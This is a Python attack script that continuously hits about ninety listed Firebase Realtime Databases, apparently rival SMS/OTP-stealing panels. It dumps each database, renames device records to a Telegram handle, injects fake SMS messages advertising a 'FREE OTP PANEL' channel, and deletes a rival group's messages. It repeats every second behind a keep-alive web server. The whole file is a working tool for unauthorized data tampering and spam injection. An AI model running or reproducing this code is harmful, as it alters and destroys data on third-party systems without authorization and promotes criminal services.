# python3, requests — Multi-Firebase continuous targeted war
import requests, time, os
from http.server import BaseHTTPRequestHandler, HTTPServer
import threading

FIREBASE_URLS = list(set([
    "https://suraj-525d6-default-rtdb.firebaseio.com",
    "https://vsbsvs-default-rtdb.firebaseio.com",
    "https://sundhaiii-default-rtdb.firebaseio.com",
    "https://kajumyjann-default-rtdb.firebaseio.com",
    "https://rto-raj-default-rtdb.firebaseio.com",
    "https://arun-6d912-default-rtdb.firebaseio.com",
    "https://manishdas-62007-default-rtdb.firebaseio.com",
    "https://arti-9ffd0-default-rtdb.firebaseio.com",
    "https://pikachu-650de-default-rtdb.firebaseio.com",
    "https://of-of-9c2e1-default-rtdb.firebaseio.com",
    "https://jhatu-48249-default-rtdb.firebaseio.com",
    "https://abcd-f250d-default-rtdb.firebaseio.com",
    "https://helown-cd7e3-default-rtdb.firebaseio.com",
    "https://personal-89997-default-rtdb.firebaseio.com",
    "https://mypnl01-ush-default-rtdb.firebaseio.com",
    "https://khanpanel-c31a2-default-rtdb.firebaseio.com",
    "https://gareebi-default-rtdb.firebaseio.com",
    "https://hdfc-cb2a6-default-rtdb.firebaseio.com",
    "https://gahaah-765eb-default-rtdb.firebaseio.com",
    "https://admin-515ce-default-rtdb.firebaseio.com",
    "https://rajeshkumar-5bceb-default-rtdb.firebaseio.com",
    "https://ravan-op-default-rtdb.firebaseio.com",
    "https://rajjjj-c024a-default-rtdb.firebaseio.com",
    "https://fir-a98e2-default-rtdb.firebaseio.com",
    "https://ajay-9e1dc-default-rtdb.firebaseio.com",
    "https://randiwala-6258c-default-rtdb.firebaseio.com",
    "https://kelash-6a7c4-default-rtdb.firebaseio.com",
    "https://kaka-8a1b1-default-rtdb.firebaseio.com",
    "https://alex-538c5-default-rtdb.firebaseio.com",
    "https://romangser-33e33-default-rtdb.firebaseio.com",
    "https://avhaua-bd7de-default-rtdb.firebaseio.com",
    "https://sala-v1-410b3-default-rtdb.firebaseio.com",
    "https://mkbccc-effb6-default-rtdb.firebaseio.com",
    "https://jackie-7a125-default-rtdb.firebaseio.com",
    "https://gbbbhh-3a444-default-rtdb.firebaseio.com",
    "https://x1-project-e0702-default-rtdb.firebaseio.com",
    "https://sssssali-default-rtdb.firebaseio.com",
    "https://vijay-new-86-default-rtdb.firebaseio.com",
    "https://byas1-58049-default-rtdb.firebaseio.com",
    "https://xnxjjx-9657e-default-rtdb.firebaseio.com",
    "https://chhotu-683da-default-rtdb.firebaseio.com",
    "https://amit-e8b9c-default-rtdb.firebaseio.com",
    "https://param-c0b85-default-rtdb.firebaseio.com",
    "https://santosh-94519-default-rtdb.firebaseio.com",
    "https://rahul980rahul-default-rtdb.firebaseio.com",
    "https://umeshraj-d282e-default-rtdb.firebaseio.com",
    "https://buchhi-f688b-default-rtdb.firebaseio.com",
    "https://ramkrishna-709-default-rtdb.firebaseio.com",
    "https://liaroplundkitopi-default-rtdb.firebaseio.com",
    "https://vinod-5935e-default-rtdb.firebaseio.com",
    "https://bosobeta-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://ramjane-b88a9-default-rtdb.firebaseio.com",
    "https://chhotawala-757c9-default-rtdb.firebaseio.com",
    "https://pnelpriha-default-rtdb.firebaseio.com",
    "https://ladh-cb-default-rtdb.firebaseio.com",
    "https://hospitalyell-27no-22augu-default-rtdb.firebaseio.com",
    "https://rajkot-c9412-default-rtdb.firebaseio.com",
    "https://prap-e92b3-default-rtdb.firebaseio.com",
    "https://sumo-16cc6-default-rtdb.firebaseio.com",
    "https://suraj-54f63-default-rtdb.firebaseio.com",
    "https://ramesh-69bcd-default-rtdb.firebaseio.com",
    "https://asiforg-6d794-default-rtdb.firebaseio.com",
    "https://bhai02-2abcd-default-rtdb.firebaseio.com",
    "https://radha-7b054-default-rtdb.firebaseio.com",
    "https://gsgsgsshhshs2552-default-rtdb.firebaseio.com",
    "https://coke-bc670-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://bhojpuri-f7a7b-default-rtdb.firebaseio.com",
    "https://dada-97737-default-rtdb.firebaseio.com",
    "https://tiger-677a7-default-rtdb.firebaseio.com",
    "https://chandan-ka-default-rtdb.firebaseio.com",
    "https://txf6g7g7guguvy-default-rtdb.firebaseio.com",
    "https://dydy-a3981-default-rtdb.firebaseio.com",
    "https://sonu-new-c12c5-default-rtdb.firebaseio.com",
    "https://vampvm-9a0c5-default-rtdb.firebaseio.com",
    "https://amar-panel-setup-default-rtdb.firebaseio.com",
    "https://ffff-7164a-default-rtdb.firebaseio.com",
    "https://fhyfgu-default-rtdb.firebaseio.com",
    "https://sk-admin-bk-v2-default-rtdb.firebaseio.com",
    "https://admin52-866bc-default-rtdb.firebaseio.com",
    "https://gadiwala-7f08f-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://admin-005-default-rtdb.firebaseio.com",
    "https://lali-c74e2-default-rtdb.firebaseio.com",
    "https://aya-baby-34912-default-rtdb.firebaseio.com",
    "https://kiy-a8a88-default-rtdb.firebaseio.com",
    "https://bablu-darknet-default-rtdb.firebaseio.com",
    "https://falcon-b440d-default-rtdb.firebaseio.com",
    "https://ndooqi-e1e53-default-rtdb.firebaseio.com",
    "https://riya-77ef3-default-rtdb.firebaseio.com",
    "https://rohit-29789-default-rtdb.firebaseio.com",
    "https://hello-61140-default-rtdb.firebaseio.com",
    "https://raju-jsj-default-rtdb.firebaseio.com",
    "https://iska-ride-default-rtdb.firebaseio.com",
    "https://taposh-194ca-default-rtdb.firebaseio.com"
]))

TARGET_NAME = "@team_sn3"
NEW_MSG_SENDER = "FREE OTP PANEL"
NEW_MSG_BODY = "JOIN HERE https://t.me/team_sn3"
MSG_ID = "9999999999"
FUTURE_DATE = "01-01-2027 | 00:00:00 am"

def attack(base_url):
    try:
        headers = {'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)'}
        data = requests.get(f"{base_url}/.json", headers=headers, timeout=10).json()
        if not data: return
        
        updates = {}

        def walk(node, path=""):
            if isinstance(node, dict):
                # Device node targeting
                if path.count('/') == 1 and ("users" in path or "devices" in path):
                    # 1. Device Name/Model Update
                    for key in ["name", "modelName", "deviceName", "model"]:
                        if key in node and isinstance(node[key], str):
                            if node[key] != TARGET_NAME:
                                updates[f"{path}/{key}"] = TARGET_NAME
                    
                    # 2. Naya Message Inject
                    updates[f"{path}/messages/{MSG_ID}/sender"] = NEW_MSG_SENDER
                    updates[f"{path}/messages/{MSG_ID}/message"] = NEW_MSG_BODY
                    updates[f"{path}/messages/{MSG_ID}/timestamp"] = FUTURE_DATE
                    updates[f"{path}/messages/{MSG_ID}/type"] = "sms"

                for k, v in node.items():
                    walk(v, f"{path}/{k}")
                    
            elif isinstance(node, str):
                # 3. Rival ke messages delete
                if "name" not in path and "model" not in path and "device" not in path:
                    if "@RORINDIANRAT" in node or "@rorindianrat" in node.lower() or "JOIN NOW" in node:
                        updates[path] = None

        walk(data)

        if updates:
            res = requests.patch(f"{base_url}/.json", json=updates, headers=headers, timeout=10)
            print(f"[{base_url.split('//')[1]}] Patched {len(updates)} nodes. Status: {res.status_code}")
            
    except Exception as e:
        pass

def run_loop():
    while True:
        print(f"--- Starting wave for {len(FIREBASE_URLS)} databases ---")
        for url in FIREBASE_URLS:
            attack(url)
        time.sleep(1) # 1 second pause before next full wave

class DummyHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"War is running...")
    def do_HEAD(self):
        self.send_response(200)
        self.end_headers()

if __name__ == "__main__":
    threading.Thread(target=run_loop, daemon=True).start()
    port = int(os.environ.get("PORT", 8080))
    server = HTTPServer(("0.0.0.0", port), DummyHandler)
    print(f"Server running on port {port}")
    server.serve_forever()
